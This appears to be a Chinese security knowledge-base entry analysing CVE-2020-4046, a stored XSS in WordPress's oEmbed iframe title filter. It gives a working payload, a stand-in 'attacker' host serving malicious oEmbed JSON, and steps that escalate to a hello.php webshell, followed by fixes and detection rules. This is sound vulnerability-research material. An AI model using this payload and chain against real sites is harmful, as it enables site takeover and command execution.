---
id: web-generic-xss-wordpress-oembed-iframe-title-attribute-breakout
title: CVE-2020-4046 WordPress 核心存储型 XSS：oEmbed iframe title 正则过滤被引号拼接绕过，投稿者帖子在管理员预览时注入 onload 并改插件 getshell
type: scenario
domain: web
path: web/generic/xss
technique: wordpress-oembed-iframe-title-attribute-breakout
tags:
- xss
- wordpress
- oembed
- stored-xss
- attribute-injection
- cve-2020-4046
- php
- cms
- rce-chain
cve:
- CVE-2020-4046
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1001
  verified_at: '2026-11-22T02:07:33+08:00'
  notes: 已对照原文与4图核对：wp_filter_oembed_iframe_title_attribute正则提取+str_replace删除导致title引号拼接逃逸出onload、贡献者Embed块+管理员查看/预览触发、改hello.php?0=uname+-a执行命令（图04实测Linux debian输出）均一致；CVE-2020-4046与5.4.2修复正确；卡片5.4.2之前为原文修复版本的自然推断；原文未列受影响区间，未设versions；PoC未实测
url: /docs/web/generic/xss/web-generic-xss-wordpress-oembed-iframe-title-attribute-breakout/
draft: false
kb_aliases:
- CVE-2020-4046
- WordPress oEmbed XSS
- wp_filter_oembed_iframe_title_attribute
- iframe title 属性逃逸
- WordPress 存储型 XSS
- oEmbed title 注入
---

## 一句话结论

WordPress 核心 `wp_filter_oembed_iframe_title_attribute()` 用正则从 oEmbed 返回的 `<iframe>` 中提取 `title` 值、再用 `str_replace` 删除原属性，但提取/删除逻辑不区分属性边界：在恶意 oEmbed HTML 里构造 `title=' width="'` 这样的引号拼接，`str_replace` 会把这串文字从另一个 `<iframe>` 的 `height` 属性值中一并删掉，使原本藏在属性值里的 `onload='alert(123)'` 变成独立事件属性。具有投稿权限的账号把伪造 oEmbed 链接嵌入帖子，管理员预览/查看该帖子时即执行存储型 XSS，可进一步改插件文件获得命令执行。

## 原理

- **oEmbed 嵌入流程**：WordPress 发帖的 Embed 功能会根据用户提供的 URL 抓取页面，若页面带 `<link type="application/json+oembed" href="...">` 则请求该 JSON，读取 `type` 与 `html` 字段，把 provider 返回的 HTML 作为帖子内容渲染（`type` 为 `rich`/`video` 时走 iframe 处理）。攻击者因此可以完全控制这段 HTML。
- **过滤函数**：`wp_filter_oembed_iframe_title_attribute($result, $data, $url)`（`wp-includes/embed.php`，由 `default-filters.php` 挂到 oEmbed 结果过滤器）先用正则 `` `<iframe[^>]*?title=(\\'|\\"|['"])([^>]*?)\1`i `` 匹配第一个 iframe 的 `title`，取第 2 组作为标题；若原 HTML 带 title，则执行 `str_replace(' title=' . 引号 . 标题 . 引号, '', $result)` 删除旧 title，再用 `str_ireplace('<iframe ', '<iframe title="' . esc_attr($title) . '" ', $result)` 插入转义后的 title。
- **缺陷本质**：正则用非贪婪匹配到“与开头相同的一个引号”就停止，但 HTML 属性解析并不是这么工作的；攻击者可以让“提取出的 title 值”里包含另一组引号/属性片段，使 `str_replace` 的删除字符串在文档其它位置再次出现。`str_replace` 是全局替换且不检查上下文，于是它在第二个 iframe 的 `height=' title=' width="''` 中删掉 `title=' width="'`，把 `height` 的值提前闭合，后面的 ` onload='alert(123)'` 就从“属性值中的字符串”变成了真正的事件属性。
- **利用链**：payload 中的第一个 `iframe` 用于让正则提取出 ` title=` width="` 作为删除串；真正的恶意 `onload` 藏在第二个 `iframe` 的属性值里，被删除操作“释放”出来。管理员浏览含该帖子的页面时，浏览器解析到 `onload` 即执行 JS。
- **从 XSS 到 getshell**：WordPress 管理员后台自带插件编辑器（`plugin-editor.php`）可改 PHP 文件；XSS 以管理员会话调用编辑器把默认存在的 `/wp-content/plugins/hello.php` 改成命令执行代码，之后访问 `hello.php?0=<cmd>` 即执行系统命令，站点完全失陷。

## 触发条件

- 目标为未修复的 WordPress（5.4.2 之前的版本；5.4.2 修复该问题），且站点的 Embed/oEmbed 功能开启、允许低权限用户使用 Embed 块。
- 攻击者拥有至少“贡献者”权限（能新建/编辑帖子并预览），或能以其它方式把 oEmbed 内容存入帖子。
- 目标服务器能访问攻击者托管页面/JSON（WordPress 有外链安全校验，但严格配置会连正常嵌入都阻断，实际站点常未开启或放宽）。
- 受害者为管理员或具有 `unfiltered_html`/插件编辑能力的用户，且会查看/预览该帖子。
- 浏览器未对 iframe 属性做额外净化；CSP 未禁止内联事件处理器（多数后台无严格 CSP）。

## 利用步骤

1. 攻击者 Web 服务器放两个文件：`payload.htm` 只含 `<link type="application/json+oembed" href="http://attacker/payload.json">`；`payload.json` 返回 `{"type":"rich","html":"<blockquote><iframe title=' width=\"'></iframe></blockquote><iframe src='noexist' title='xxx' height=' title=' width=\"'' onload='eval(String.fromCharCode(...))'\"></iframe>"}`（原文用 String.fromCharCode 编码完整利用脚本避免引号/转义问题）。
2. 用贡献者账号新建帖子，标题诱导管理员查看（如 “please review me admin”），用 Embed 块填入 `http://attacker/payload.htm` 并保存/预览。
3. WordPress 抓取 oEmbed JSON，把恶意 HTML 存入帖子内容；过滤函数处理后 `onload` 属性被“释放”。
4. 管理员在后台列表点击 Preview/Edit 或前台查看文章时，`onload` 中的 JS 以其会话执行。
5. JS 调用插件编辑器把 `hello.php` 改写为命令执行代码（参考 g0blinResearch 的 WordPress XSS→getshell 思路），随后访问 `hello.php?0=uname+-a` 验证命令执行。

## PoC

恶意 oEmbed HTML（原文示例，`onload` 内可替换为完整利用脚本）：

```html
<blockquote><iframe title=' width="'></iframe></blockquote><iframe src='noexist' title='xxx'
height=' title=' width="'' onload='alert(123)'"></iframe>
```

过滤后（关键变化：第二段 `height=' ' onload='alert(123)'`）：

```html
<blockquote><iframe ></iframe></blockquote><iframe src='noexist' title='xxx'
height=' ' onload='alert(123)'"></iframe>
```

验证命令执行：`/wp-content/plugins/hello.php?0=uname+-a` 返回 `Linux debian ...`。

## 变体与关联

- **同类根因**：用正则提取 HTML 属性再字符串删除/替换的“净化”逻辑都可能被引号/实体/多标签拼接绕过；修复应使用 HTML 解析器（DOM/HTML5 解析）而不是正则。
- **利用面扩展**：不仅 `onload`，`src` 改成 `javascript:`、`srcdoc`、`style` 等属性同样可注入；也可针对其它 oEmbed provider 字段（title/description）尝试。
- **后续链条**：低权限存储型 XSS 在 WordPress 中常通过管理员查看后台列表（帖子列表预览、评论审核、插件页面）触发；获得管理员会话后可用插件/主题编辑器 getshell，或创建管理员账号持久化。
- **防护差异**：禁用 `DISALLOW_FILE_EDIT` 可切断 XSS→改插件 getshell 这一步，但不阻止 XSS 本身。

## 检测与防御

- **修复**：升级 WordPress 至 5.4.2 及以上（该版本重写了 title 属性处理，改用 HTML 解析而非正则删除）。
- **权限侧**：限制低权限角色使用 Embed/oEmbed（`remove_filter`/禁用 embed），贡献者帖子必须经审核；对 `unfiltered_html` 严格限制。
- **纵深防御**：常量 `DISALLOW_FILE_EDIT` 禁用后台插件/主题编辑器；管理员后台启用严格 CSP（禁内联事件）；限制服务器出网访问未知域，减少 oEmbed 抓取攻击面。
- **检测**：审计帖子内容中 `<iframe` 的异常属性组合（同一标签多个 title/height 内含 `title=`、事件属性）；监控贡献者帖子被管理员频繁预览；检测 `hello.php` 等插件文件 mtime/content 变更（文件完整性监控）；关注 `plugin-editor.php` 异常 POST。
- **WAF**：拦截 oEmbed JSON/HTML 中的 `<iframe` + `onload`/`javascript:` 组合，但需注意合法嵌入也可能含 iframe，规则要结合来源。
